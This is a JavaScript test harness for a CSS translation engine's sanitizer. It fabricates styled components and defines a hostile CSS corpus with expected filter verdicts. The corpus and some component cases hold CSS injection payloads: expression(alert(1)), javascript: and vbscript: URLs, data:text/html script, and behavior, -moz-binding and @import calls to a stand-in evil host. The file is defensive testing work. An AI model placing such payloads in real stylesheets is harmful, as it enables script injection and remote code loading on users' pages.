'use strict';
/*
 * Phase 4 Group A1/A3: fabricated gap and component harness plus the
 * hostile CSS corpus for the CSS Translation Engine.
 *
 * Every case is fabricated data only. Component cases run through the
 * real mapper (mapElement) so gap CSS in the A2 snapshot is mapper
 * output, not hand-written expectation. Gap cases fabricate a
 * classified-gap-shaped record directly for sanitizer and validation
 * work that must not depend on a component producing that exact gap.
 * Target Custom CSS states (available / unknown / unavailable) are
 * injectable through mapper options, matching the Phase 3 gate.
 */
var knowledge = require('./knowledge-harness.js');

function comp(id, overrides) {
  var base = knowledge.fabricatedComponent({ id: id });
  Object.keys(overrides || {}).forEach(function (k) {
    base[k] = overrides[k];
  });
  return base;
}

function matchedRule(selector, declarations, extra) {
  var rule = {
    selector: selector,
    origin: 'author',
    media_queries: [],
    declarations: declarations,
    cascade_index: 0
  };
  Object.keys(extra || {}).forEach(function (k) { rule[k] = extra[k]; });
  return rule;
}

/* One fabricated component per current gap kind (mapper gapCss and
 * stateGaps), plus responsive css:null, pseudo hostile authored
 * declarations, and authored/computed pairing shapes for Group C. */
function componentCases() {
  return [
    { name: 'gradient-text', component: comp('cmp-css-gradient-text', {
      styles: { color: 'rgba(0, 0, 0, 0)', 'font-size': '40px',
        'background-image':
          'linear-gradient(90deg, rgb(37, 99, 235), rgb(16, 185, 129))' }
    }) },
    { name: 'multi-layer-shadow', component: comp('cmp-css-shadow', {
      type: 'card', tag: 'article', text: '',
      styles: { padding: '24px',
        'box-shadow': '0 1px 2px rgba(0, 0, 0, 0.1), ' +
          '0 12px 32px rgba(15, 23, 42, 0.18)' },
      children: []
    }) },
    { name: 'multi-layer-text-shadow',
      component: comp('cmp-css-text-shadow', {
        styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px',
          'text-shadow': '0 1px 0 rgb(255, 255, 255), ' +
            '0 8px 24px rgba(15, 23, 42, 0.35)' }
      }) },
    { name: 'elliptical-radius', component: comp('cmp-css-radius', {
      type: 'card', tag: 'article', text: '',
      styles: { padding: '24px',
        'border-radius': '40px 40px 8px 8px / 24px 24px 8px 8px' },
      children: []
    }) },
    { name: 'backdrop-filter', component: comp('cmp-css-backdrop', {
      type: 'card', tag: 'article', text: '',
      styles: { padding: '24px', 'backdrop-filter': 'blur(12px)' },
      children: []
    }) },
    { name: 'clip-path', component: comp('cmp-css-clip', {
      type: 'image', tag: 'img', text: '', alt: 'Fabricated',
      src: 'https://example.invalid/fabricated.png',
      styles: { 'clip-path': 'polygon(0 0, 100% 0, 100% 88%, 0 100%)' }
    }) },
    { name: 'pseudo-benign', component: comp('cmp-css-pseudo', {
      styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px' },
      hifi: { pseudo: { before: [matchedRule('.fab-heading::before', {
        content: '""', display: 'block', width: '48px', height: '4px',
        'background-color': 'rgb(37, 99, 235)'
      })] } }
    }) },
    { name: 'pseudo-hostile', component: comp('cmp-css-pseudo-hostile', {
      styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px' },
      hifi: { pseudo: { after: [matchedRule('.fab-hostile::after', {
        content: '""',
        display: 'block',
        width: '24px',
        behavior: 'url(https://evil.example.invalid/x.htc)',
        'background-image':
          'url("https://cdn.example.invalid/dot.png?token=SECRETTOKEN&v=2")',
        color: 'rgb(220, 38, 38)'
      }, { important: ['color'] })] } }
    }) },
    { name: 'clamp-font-size', component: comp('cmp-css-clamp', {
      styles: { color: 'rgb(17, 24, 39)', 'font-size': '44px' },
      hifi: { matched_rules: [matchedRule('.fab-heading', {
        'font-size': 'clamp(28px, 4vw, 56px)'
      })] }
    }) },
    { name: 'clamp-letter-spacing',
      component: comp('cmp-css-clamp-spacing', {
        styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px',
          'letter-spacing': '1.2px' },
        hifi: { matched_rules: [matchedRule('.fab-heading', {
          'letter-spacing': 'clamp(0.5px, 0.2vw, 2px)'
        })] }
      }) },
    { name: 'hover-focus-state', component: comp('cmp-css-state', {
      type: 'button', tag: 'a', text: 'Fabricated action',
      href: 'https://example.invalid/action',
      styles: { color: 'rgb(255, 255, 255)',
        'background-color': 'rgb(37, 99, 235)', padding: '12px 24px' },
      hifi: {
        hover: { transform: 'translateY(-2px)',
          'box-shadow': '0 10px 24px rgba(37, 99, 235, 0.35)' },
        focus: { outline: '3px solid rgb(147, 197, 253)' },
        animation: { 'transition-property': 'transform, box-shadow',
          'transition-duration': '0.2s',
          'transition-timing-function': 'ease' }
      }
    }) },
    { name: 'transform', component: comp('cmp-css-transform', {
      type: 'card', tag: 'article', text: '',
      styles: { padding: '24px', transform: 'rotate(-2deg)' },
      children: []
    }) },
    { name: 'compound-filter', component: comp('cmp-css-filter', {
      type: 'image', tag: 'img', text: '', alt: 'Fabricated',
      src: 'https://example.invalid/fabricated.png',
      styles: { filter: 'saturate(1.2) contrast(1.05)' }
    }) },
    { name: 'relative-offset', component: comp('cmp-css-relative', {
      type: 'card', tag: 'article', text: '',
      styles: { padding: '24px', position: 'relative', top: '-12px',
        'z-index': '2' },
      children: []
    }) },
    { name: 'overflow', component: comp('cmp-css-overflow', {
      styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px',
        overflow: 'hidden' }
    }) },
    { name: 'gradient-form-submit', component: comp('cmp-css-form', {
      type: 'form', tag: 'form', text: '',
      styles: { color: 'rgb(17, 24, 39)',
        'background-image':
          'linear-gradient(90deg, rgb(37, 99, 235), rgb(16, 185, 129))' },
      form: { fields: [{ type: 'email', name: 'email',
        label: 'Email', placeholder: '', required: true }],
        submit_text: 'Send' },
      children: []
    }) },
    /* Phase 4 F1: a smooth gradient with a blend mode is a
     * genuine gradient-background gap (blend has no native
     * background control), unlike the plain form gradient above
     * which the Advanced background gradient controls now carry
     * natively (deliberate Batch 2 behaviour change). */
    { name: 'gradient-blend', component: comp('cmp-css-blend', {
      styles: { color: 'rgb(17, 24, 39)',
        'background-image':
          'linear-gradient(90deg, rgb(37, 99, 235), rgb(16, 185, 129))',
        'background-blend-mode': 'multiply' }
    }) },
    { name: 'responsive-css-null',
      component: comp('cmp-css-responsive', {
        styles: { color: 'rgb(17, 24, 39)', 'font-size': '32px',
          'overflow-x': 'visible' },
        responsive: { mobile: { overflow_x: 'hidden' } }
      }) },
    { name: 'media-scoped-authored',
      component: comp('cmp-css-media-authored', {
        styles: { color: 'rgb(17, 24, 39)', 'font-size': '30px' },
        hifi: { matched_rules: [matchedRule('.fab-heading', {
          'font-size': 'clamp(20px, 6vw, 30px)'
        }, { media_queries: ['(max-width: 600px)'] })] }
      }) },
    { name: 'conflict-indeterminable',
      component: comp('cmp-css-conflict', {
        styles: { color: 'rgb(17, 24, 39)', 'font-size': '40px',
          'backdrop-filter': 'blur(8px)' },
        hifi: {
          matched_rules: [
            matchedRule('.fab-card', { 'backdrop-filter': 'blur(8px)' },
              { cascade_index: 0 }),
            matchedRule('#fab-card', { 'backdrop-filter': 'blur(16px)' },
              { cascade_index: 1 })
          ],
          conflicts: [{
            property: 'backdrop-filter', determinable: false,
            winner_index: null, evidence: 'Inferred',
            declarations: [
              { value: 'blur(8px)', selector: '.fab-card',
                origin: 'author', important: false,
                media_queries: [], cascade_index: 0 },
              { value: 'blur(16px)', selector: '#fab-card',
                origin: 'author', important: false,
                media_queries: [], cascade_index: 1 }
            ]
          }]
        }
      }) },
    { name: 'inline-authored', component: comp('cmp-css-inline', {
      styles: { color: 'rgb(17, 24, 39)', 'font-size': '36px' },
      inline_style: { origin: 'inline', media_queries: [],
        declarations: { 'font-size': 'clamp(24px, 3vw, 44px)' } }
    }) }
  ];
}

/* Fabricated classified gaps that no single component case produces:
 * scoped-media-query recommendation context (Phase 2 record shape,
 * css_generated false until Group G) and an emptied-by-filtering gap. */
function fabricatedGaps() {
  return [
    { name: 'scoped-media-query-recommendation',
      gap: { name: 'Responsive font-size on Mobile',
        reason: 'Confirmed authored threshold 900px (Source); ' +
          'scoped CSS media query recommended, CSS generation is ' +
          'Phase 4 Group G.',
        css: null, property: 'font-size', device_mode: 'mobile',
        value: '24px', evidence: 'Measured',
        recommendation: { recommendation: 'scoped-css-media-query',
          css_generated: false,
          threshold_evidence: { exact_value: 900,
            direction: 'max-width', evidence: 'Source' } } } },
    { name: 'emptied-by-filtering',
      gap: { name: 'Pseudo-element decoration (::before)',
        reason: 'The source builds this decoration with a ::before ' +
          'layer; the widget has no native control for it.',
        css: 'selector .elementor-heading-title::before {\n' +
          '  behavior: url(https://evil.example.invalid/x.htc);\n' +
          '  -moz-binding: url(https://evil.example.invalid/x.xml#x);\n}' } }
  ];
}

function targetOptions(customCss) {
  return { target: { custom_css: customCss || 'unknown',
    custom_css_source: 'user-declared' } };
}

/* Run every component case through the real mapper. Returns a plain
 * deterministic summary: case name, widget, gaps (name, css,
 * classification kind) in order. */
function runComponentCases(mapper, pack, kb, customCss) {
  return componentCases().map(function (testCase) {
    var mapped = mapper.mapElement(
      JSON.parse(JSON.stringify(testCase.component)), 0, pack, kb, [],
      targetOptions(customCss));
    return {
      name: testCase.name,
      widgetKey: mapped.widgetKey,
      kind: mapped.kind,
      gaps: (mapped.gaps || []).map(function (g) {
        return { name: g.name, css: g.css === undefined ? null : g.css,
          kind: g.classification ? g.classification.kind : null };
      }),
      mapped: mapped
    };
  });
}

function snapshotOf(results) {
  return {
    note: 'Phase 4 A2 baseline gap CSS snapshot over the fabricated ' +
      'harness corpus, captured from mapper output before Group D ' +
      'filtering. Benign blocks must stay byte-identical through ' +
      'translation; the pseudo-hostile and media-scoped-authored blocks are the deliberate diffs ' +
      'Group D makes (unsafe declarations dropped, token query ' +
      'parameter stripped, unjustified importance removed; media-scoped authored value wrapped in its media query instead of emitted bare).',
    cases: results.map(function (r) {
      return { name: r.name, widgetKey: r.widgetKey, gaps: r.gaps };
    })
  };
}

function compareSnapshot(snapshot, results) {
  var current = snapshotOf(results).cases;
  var diffs = [];
  var expected = {};
  (snapshot.cases || []).forEach(function (c) { expected[c.name] = c; });
  current.forEach(function (c) {
    var exp = expected[c.name];
    if (!exp) { diffs.push(c.name + ': not in snapshot'); return; }
    if (JSON.stringify(exp.gaps) !== JSON.stringify(c.gaps)) {
      diffs.push(c.name + ': gap CSS differs from snapshot');
    }
  });
  Object.keys(expected).forEach(function (name) {
    if (!current.some(function (c) { return c.name === name; })) {
      diffs.push(name + ': missing from current run');
    }
  });
  return diffs;
}

/*
 * A3 hostile CSS corpus. Each entry names the expected filter
 * verdict class Group D must satisfy: drop (declaration or rule
 * removed with reason), rewrite (kept in altered safe form, for
 * example importance stripped or token parameter removed), label
 * (kept with an explicit label and asset reference), keep (benign,
 * byte-identical).
 */
var HOSTILE_CORPUS = [
  { id: 'at-import', verdict: 'drop',
    css: '@import url("https://evil.example.invalid/x.css");\n' +
      'selector { color: rgb(1, 2, 3); }' },
  { id: 'at-keyframes', verdict: 'drop',
    css: '@keyframes fab { from { opacity: 0; } to { opacity: 1; } }\n' +
      'selector { color: rgb(1, 2, 3); }' },
  { id: 'at-font-face', verdict: 'drop',
    css: '@font-face { font-family: Fab; ' +
      'src: url(https://evil.example.invalid/f.woff2); }\n' +
      'selector { color: rgb(1, 2, 3); }' },
  { id: 'expression', verdict: 'drop',
    css: 'selector { width: expression(alert(1)); ' +
      'color: rgb(1, 2, 3); }' },
  { id: 'behavior', verdict: 'drop',
    css: 'selector { behavior: url(x.htc); color: rgb(1, 2, 3); }' },
  { id: 'moz-binding', verdict: 'drop',
    css: 'selector { -moz-binding: url(x.xml#x); ' +
      'color: rgb(1, 2, 3); }' },
  { id: 'javascript-url', verdict: 'drop',
    css: 'selector { background-image: url("javascript:alert(1)"); ' +
      'color: rgb(1, 2, 3); }' },
  { id: 'vbscript-url', verdict: 'drop',
    css: 'selector { background-image: url("vbscript:msgbox(1)"); ' +
      'color: rgb(1, 2, 3); }' },
  { id: 'data-text-html-url', verdict: 'drop',
    css: 'selector { background-image: ' +
      'url("data:text/html,<script>alert(1)</script>"); ' +
      'color: rgb(1, 2, 3); }' },
  { id: 'unknown-origin-url', verdict: 'label',
    css: 'selector { background-image: ' +
      'url("https://cdn.example.invalid/pattern.png"); }' },
  { id: 'token-url', verdict: 'rewrite',
    css: 'selector { background-image: url("https://cdn.' +
      'example.invalid/p.png?access_token=SECRETTOKEN&v=3"); }' },
  { id: 'data-image-url', verdict: 'label',
    css: 'selector { background-image: url("data:image/png;base64,' +
      'iVBORw0KGgo="); }' },
  { id: 'relative-url', verdict: 'label',
    css: 'selector { background-image: url("/images/pattern.png"); }' },
  { id: 'global-reset-star', verdict: 'drop',
    css: '* { margin: 0; padding: 0; }\n' +
      'selector { color: rgb(1, 2, 3); }' },
  { id: 'bare-h2', verdict: 'drop',
    css: 'h2 { font-size: 99px; }\nselector { color: rgb(1, 2, 3); }' },
  { id: 'bare-img', verdict: 'drop',
    css: 'img { width: 100%; }\nselector { color: rgb(1, 2, 3); }' },
  { id: 'source-class', verdict: 'drop',
    css: '.hero-card { padding: 32px; }\n' +
      'selector { color: rgb(1, 2, 3); }' },
  { id: 'hide-display-none', verdict: 'drop',
    css: 'selector { display: none; color: rgb(1, 2, 3); }' },
  { id: 'hide-visibility', verdict: 'drop',
    css: 'selector { visibility: hidden; color: rgb(1, 2, 3); }' },
  { id: 'hide-opacity-zero', verdict: 'drop',
    css: 'selector { opacity: 0; color: rgb(1, 2, 3); }' },
  { id: 'hide-zero-size', verdict: 'drop',
    css: 'selector { width: 0; height: 0px; color: rgb(1, 2, 3); }' },
  { id: 'important-storm', verdict: 'rewrite',
    css: 'selector { color: rgb(1, 2, 3) !important; ' +
      'font-size: 20px !important; }' },
  { id: 'unbalanced-braces', verdict: 'drop',
    css: 'selector { color: rgb(1, 2, 3); font-size: 20px;' },
  { id: 'unknown-property', verdict: 'drop',
    css: 'selector { made-up-property: 12px; color: rgb(1, 2, 3); }' },
  { id: 'stray-brace-value', verdict: 'drop',
    css: 'selector { color: rgb(1, 2, 3)}; font-size: 20px; }' },
  { id: 'content-on-element', verdict: 'drop',
    css: 'selector { content: "Buy now"; color: rgb(1, 2, 3); }' },
  { id: 'pseudo-content-decoration', verdict: 'label',
    context: 'pseudo',
    css: 'selector::before { content: ""; display: block; ' +
      'width: 24px; }' },
  { id: 'pseudo-hide-decoration', verdict: 'label',
    context: 'pseudo',
    css: 'selector::before { content: ""; display: none; }' },
  { id: 'benign-gradient-text', verdict: 'keep',
    css: 'selector .elementor-heading-title {\n' +
      '  background-image: linear-gradient(90deg, ' +
      'rgb(37, 99, 235), rgb(16, 185, 129));\n' +
      '  -webkit-background-clip: text;\n' +
      '  background-clip: text;\n' +
      '  -webkit-text-fill-color: transparent;\n' +
      '  color: transparent;\n}' },
  { id: 'benign-media-scoped', verdict: 'keep',
    css: '@media (max-width: 600px) {\n' +
      '  selector .elementor-heading-title {\n' +
      '    font-size: clamp(20px, 6vw, 30px);\n  }\n}' }
];

module.exports = {
  componentCases: componentCases,
  fabricatedGaps: fabricatedGaps,
  matchedRule: matchedRule,
  targetOptions: targetOptions,
  runComponentCases: runComponentCases,
  snapshotOf: snapshotOf,
  compareSnapshot: compareSnapshot,
  HOSTILE_CORPUS: HOSTILE_CORPUS
};
